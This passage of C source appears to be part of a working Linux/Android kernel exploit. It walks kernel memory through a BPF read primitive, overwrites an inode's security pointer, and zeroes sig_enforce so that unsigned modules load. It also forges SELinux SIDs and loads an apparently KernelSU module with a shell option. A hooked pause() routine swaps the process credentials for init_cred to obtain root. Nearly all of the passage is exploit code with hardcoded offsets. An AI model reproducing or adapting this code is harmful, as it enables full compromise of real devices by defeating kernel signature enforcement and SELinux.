                memset(g_blog, 0, sizeof(g_blog)); errno = 0;
                int pfd = bpf_install_read_prog(mfd); int pe = errno;
                if (pfd < 0) { lg("BPFPROG sid=%u errno=%d log=%.260s", sid, pe, g_blog); close(mfd); continue; }
                errno = 0; int rfd = bpf_attach_sched(pfd); int re = errno;
                if (rfd < 0) { lg("BPFRTP sid=%u errno=%d", sid, re); close(pfd); close(mfd); continue; }
                g_bmap = mfd; g_bprog = pfd; g_brtp = rfd; bpf_sid = sid;
            }
            lg("BPF ready sid=%u", bpf_sid);
            if (bpf_sid) {
                uint64_t tv = 0; int tr = bpf_rd64(gtext + OFF_SIG_ENFORCE, &tv);
                lg("BPF TEST sig_enforce qword=%#llx ret=%d", (unsigned long long)tv, tr);
                {
                    uint64_t kvo = 0;
                    int kvr = bpf_rd64(gtext + 0x1d31f70UL, &kvo);
                    lg("KIMAGE_VOFFSET qword=%#llx ret=%d", (unsigned long long)kvo, kvr);
                    if (kvr == 0 && kvo) {
                        snprintf(params, sizeof(params),
                                 "kln=0x%lx level=3 allow_shell=1 stop_at=%d ksu_trace_addr=0x%lx "
                                 "sys_call_table=0x%lx ni_syscall=0x%lx mark_pids=%s kimage_voffset=0x%llx",
                                 kln, g_stop_at, gtext + 0x238e284UL, gtext + 0x1581ea0UL,
                                 gtext + 0x58230UL, g_mark_arg, (unsigned long long)kvo);
                    }
                }
                errno = 0; int fakemap = bpf_open_map(); int fme = errno;
                lg("FAKEMAP fd=%d errno=%d", fakemap, fme);
                int capfd[32]; for (int i = 0; i < 32; i++) capfd[i] = -1;
                int firstfd = -1;
                for (int ci = 0; ci < n_cap; ci++) {
                    unsigned int cs = cap_sids[ci];
                    install_fake_sid(cs);
                    fresh_ctx(ctx, sizeof(ctx));
                    errno = 0; int fd = open(kpath, O_RDONLY); int oe = errno;
                    lg("CAPOPEN sid=%u ctx=[%s] fd=%d errno=%d", cs, ctx, fd, oe);
                    if (fd >= 0) { capfd[ci] = fd; if (firstfd < 0) firstfd = fd; }
                }
                if (firstfd >= 0) {
                    unsigned long gcur2 = *(volatile unsigned long *)(main_base + OFF_G_CUR);
                    uint64_t files = 0, fdt = 0, fdarr = 0, filep = 0, inode = 0, isec = 0, isecsidw = 0;
                    int r_files = bpf_rd64(gcur2 + 0x7e8, &files);
                    int r_fdt = files ? bpf_rd64(files + 0x20, &fdt) : -1;
                    int r_fdarr = fdt ? bpf_rd64(fdt + 0x8, &fdarr) : -1;
                    int r_file = fdarr ? bpf_rd64(fdarr + (uint64_t)(unsigned)firstfd * 8, &filep) : -1;
                    int r_inode = filep ? bpf_rd64(filep + 0x20, &inode) : -1;
                    int r_isec = inode ? bpf_rd64(inode + 0x38, &isec) : -1;
                    int r_sid = isec ? bpf_rd64(isec + 0x1c, &isecsidw) : -1;
                    lg("WALK task=%#lx ret=%d files=%#llx fdt=%#llx fdarr=%#llx file=%#llx inode=%#llx isec=%#llx sidw=%#llx r=%d,%d,%d,%d,%d,%d,%d",
                       gcur2, r_files, (unsigned long long)files, (unsigned long long)fdt, (unsigned long long)fdarr,
                       (unsigned long long)filep, (unsigned long long)inode, (unsigned long long)isec, (unsigned long long)isecsidw,
                       r_files, r_fdt, r_fdarr, r_file, r_inode, r_isec, r_sid);
                    if (inode && isec) {
                        unsigned long X = (unsigned long)(inode + 0x38);
                        unsigned long Vmap = 0; int map_ready = 0;
                        uint64_t fk[8]; memset(fk, 0, sizeof(fk));
                        if (fakemap >= 0) {
                            install_fake_sid(bpf_sid);
                            uint64_t marker = 0x4b53554d41505631ULL;
                            struct kbpval mv; memset(&mv, 0, sizeof(mv)); mv.addr = marker;
                            errno = 0; int ur = bpf_map_write_raw(fakemap, &mv); int ue = errno;
                            uint64_t mfile = 0, mptr = 0;
                            int rmf = bpf_rd64(fdarr + (uint64_t)(unsigned)fakemap * 8, &mfile);
                            int rmp = mfile ? bpf_rd64(mfile + 0xd8, &mptr) : -1;
                            int valoff = -1;
                            for (int off = 0; mptr && off < 0x600; off += 8) {
                                uint64_t q = 0;
                                if (bpf_rd64(mptr + (uint64_t)off, &q) == 0 && q == marker) { valoff = off; break; }
                            }
                            int copyok = 1;
                            for (int i = 0; i < 8; i++) if (bpf_rd64(isec + (uint64_t)i * 8, &fk[i]) != 0) copyok = 0;
                            lg("FAKEMAP upd=%d/%d file=%#llx map=%#llx off=%#x rmf=%d rmp=%d copy=%d", ur, ue, (unsigned long long)mfile, (unsigned long long)mptr, valoff, rmf, rmp, copyok);
                            if (valoff >= 0 && copyok) {
                                int uw = bpf_map_write_raw(fakemap, fk); int uwe = errno;
                                Vmap = (unsigned long)(mptr + (uint64_t)valoff);
                                map_ready = (uw == 0);
                                lg("FAKEMAP value=%#lx update=%d errno=%d origsid=%#x", Vmap, uw, uwe, (unsigned)(fk[3] >> 32));
                            }
                        }
                        int overwritten = 0;
                        unsigned long V = Vmap;
                        lg("OVERWRITE X=%#lx V=%#lx old=%#llx map_ready=%d", X, V, (unsigned long long)isec, map_ready);
                        if (map_ready) {
                            /* Phase Z: zero sig_enforce through the collateral half of the primitive:
                             * stage(S-8, 0) writes *(S) = 0. */
                            unsigned long S = (unsigned long)(gtext + OFF_SIG_ENFORCE);
                            int zused = 0;
                            for (int z = 0; z < 3; z++) {
                                unsigned long zres = 0;
                                int zidx = STAGE_HELPER;
                                int zr = helper_stage_idx(zidx, S - 8UL, 0UL, &zres);
                                zused++;
                                install_fake_sid(bpf_sid);
                                uint64_t se = 0; int sr = bpf_rd64(S, &se);
                                lg("SIGZERO#%d h=%d hr=%d st=%ld read_ret=%d qword=%#llx low=%u", z, zidx, zr, (long)zres, sr, (unsigned long long)se, (unsigned)(se & 0xffffffffULL));
                                if ((int)sr == 0 && (se & 0xffffffffULL) == 0) break;
                            }
                            {
                                uint64_t zfinal = 0;
                                bpf_rd64(S, &zfinal);
                                if ((zfinal & 0xffffffffULL) != 0) {
                                    lg("SIGZERO cap reached with sig_enforce=%u; aborting boot",
                                       (unsigned)(zfinal & 0xffffffffULL));
                                    for (;;) { struct timespec ts = { 1, 0 }; syscall(SYS_nanosleep, &ts, NULL); }
                                }
                            }
                            uint64_t c0 = 0; int cr0 = bpf_rd64(V + 8, &c0);
                            lg("COLLATERAL before V+8=%#llx ret=%d real=%#llx zused=%d", (unsigned long long)c0, cr0, (unsigned long long)fk[1], zused);
                            int max_at = 4;
                            for (int at = 0; at < max_at && !overwritten; at++) {
                                unsigned long h2 = 0;
                                int hidx = STAGE_HELPER;
                                int r2 = helper_stage_idx(hidx, V, X, &h2);
                                install_fake_sid(bpf_sid);
                                uint64_t now = 0; int rr = bpf_rd64(X, &now);
                                overwritten = ((int)rr == 0 && now == (uint64_t)V);
                                lg("HELPER#%d h=%d hr=%d stage_ret=%ld read_ret=%d Xnow=%#llx match=%d", at, hidx, r2, (long)h2, rr, (unsigned long long)now, overwritten);
                            }
                            install_fake_sid(bpf_sid);
                            uint64_t c1 = 0; int cr1 = bpf_rd64(V + 8, &c1);
                            lg("COLLATERAL after V+8=%#llx ret=%d expectedX=%#lx matchcol=%d", (unsigned long long)c1, cr1, X, c1 == (uint64_t)X);
                        }
                        if (overwritten) {
                            uint64_t se = 0; int sr = bpf_rd64(gtext + OFF_SIG_ENFORCE, &se);
                            lg("OVW confirmed X=%#lx V=%#lx sig_enforce=%u", X, V, (unsigned)(se & 0xffffffffULL));
                            fk[3] = (fk[3] & 0xffffffffULL) | ((uint64_t)33ULL << 32);
                            errno = 0; int uw = bpf_map_write_raw(fakemap, fk); int uwe = errno;
                            lg("FK sid=33 update=%d errno=%d word=%#llx", uw, uwe, (unsigned long long)fk[3]);
                            {
                                pid_t mp = fork();
                                if (mp == 0) {
                                    struct timespec mts = { 0, 500000000 };
                                    syscall(SYS_nanosleep, &mts, NULL);
                                    static char kb[131072];
                                    for (int pi = 0; pi < 8; pi++) {
                                        int pfd = open("/proc/ksu_progress", O_RDONLY);
                                        if (pfd >= 0) {
                                            char pb[64]; memset(pb, 0, sizeof(pb));
                                            ssize_t pn = read(pfd, pb, sizeof(pb) - 1); int pe = errno; close(pfd);
                                            for (ssize_t k = 0; k < pn; k++) if (pb[k] == 10) pb[k] = 0;
                                            lg("PROGRESS#%d [%s] pn=%zd errno=%d", pi, pb, pn, pe);
                                        } else lg("PROGRESS#%d open errno=%d", pi, errno);
                                        struct timespec pts = { 0, 300000000 }; syscall(SYS_nanosleep, &pts, NULL);
                                    }
                                    long sz = syscall(SYS_syslog, 10, NULL, 0);
                                    lg("KLOG size=%ld errno=%d", sz, errno);
                                    errno = 0;
                                    long rn = syscall(SYS_syslog, 3, kb, sizeof(kb) - 1);
                                    lg("KLOG read=%ld errno=%d", rn, errno);
                                    if (rn > 0) {
                                        kb[rn] = 0;
                                        char *p = kb;
                                        while (*p) {
                                            char *e = strchr(p, 10);
                                            if (e) *e = 0;
                                            if (strstr(p, "kernelsu") || strstr(p, "KernelSU") || strstr(p, "KernelSU") || strstr(p, "ksu") || strstr(p, "welcome")) lg("KLOG %s", p);
                                            if (!e) break;
                                            p = e + 1;
                                        }
                                    }
                                    _exit(0);
                                } else if (mp > 0) lg("KLOG monitor forked pid=%d", (int)mp);
                            }
                            int fdv = -1;
                            for (int ci = 0; ci < n_cap; ci++) if (capfd[ci] >= 0) { fdv = capfd[ci]; break; }
                            static const unsigned int order[4] = { 327, 330, 316, 515 };
                            for (int oi = 0; oi < 4 && fdv >= 0 && !loaded; oi++) {
                                unsigned int src = order[oi];
                                int cap_ok = 0; for (int ci = 0; ci < n_cap; ci++) if (cap_sids[ci] == src) cap_ok = 1;
                                if (!cap_ok) continue;
                                install_fake_sid(src);
                                errno = 0; long fr = syscall(__NR_finit_module, fdv, params, 0); int fe = errno;
                                lg("FINALTRY src=%u sid=33 fd=%d ret=%ld errno=%d", src, fdv, fr, fe);
                                if (fr == 0) { loaded = 1; found_sid = src; found_target_sid = 33; last_err = 0; break; }
                                last_err = fe;
                            }
                        }
                    }
                }
            }
        }
    }
    if (loaded) {
        lg("init_module SUCCESS, launching setup script");
        run_setup();
        lg("setup complete uid=%d euid=%d", (int)getuid(), (int)geteuid());
    }
    lg("takeover finished; parking");
}
int pause(void) {
    if (!taken) {
        taken = 1;
        long uid = syscall(SYS_getuid), euid = syscall(SYS_geteuid);
        if (uid != 0 || euid != 0) {
            unsigned long gtext = *(volatile unsigned long *)(main_base + OFF_G_TEXT);
            unsigned long gcur = *(volatile unsigned long *)(main_base + OFF_G_CUR);
            unsigned long F = gcur + COMM_TSEC_OFF;
            unsigned long right = gtext + OFF_INIT_CRED + 0x78UL;
            int (*stage)(uint64_t, uint64_t) = (int (*)(uint64_t, uint64_t))(main_base + OFF_RUN_STAGE);
            lg("ROOTMISS original pause uid=%ld euid=%ld, retrying ACTUAL/cred", uid, euid);
            for (int ai = 0; ai < 8; ai++) {
                install_fake_sid(1);
                int pr = stage(F, right);
                lg("RETRY ACTUAL#%d stage_ret=%d", ai, pr);
                if (pr != 0) break;
            }
            for (int ri = 0; ri < 16; ri++) {
                install_fake_sid(1);
                int pr = stage(gtext + OFF_INIT_CRED, gcur + 0x618UL);
                uid = syscall(SYS_getuid); euid = syscall(SYS_geteuid);
                lg("RETRY CRED#%d stage_ret=%d uid=%ld euid=%ld", ri, pr, uid, euid);
                if (pr != 0) break;
                if (uid == 0 && euid == 0) break;
            }
        }
        if (syscall(SYS_getuid) == 0 && syscall(SYS_geteuid) == 0) {
            int fake = install_fake_sid(1);
            lg("ROOT pause takeover uid=0 fake_sid1=%d errno=%d", fake, errno);
            takeover();
        } else {
            lg("root retry failed uid=%ld euid=%ld", syscall(SYS_getuid), syscall(SYS_geteuid));
        }
    }
    for (;;) { struct timespec ts = { 1, 0 }; syscall(SYS_nanosleep, &ts, NULL); }
}
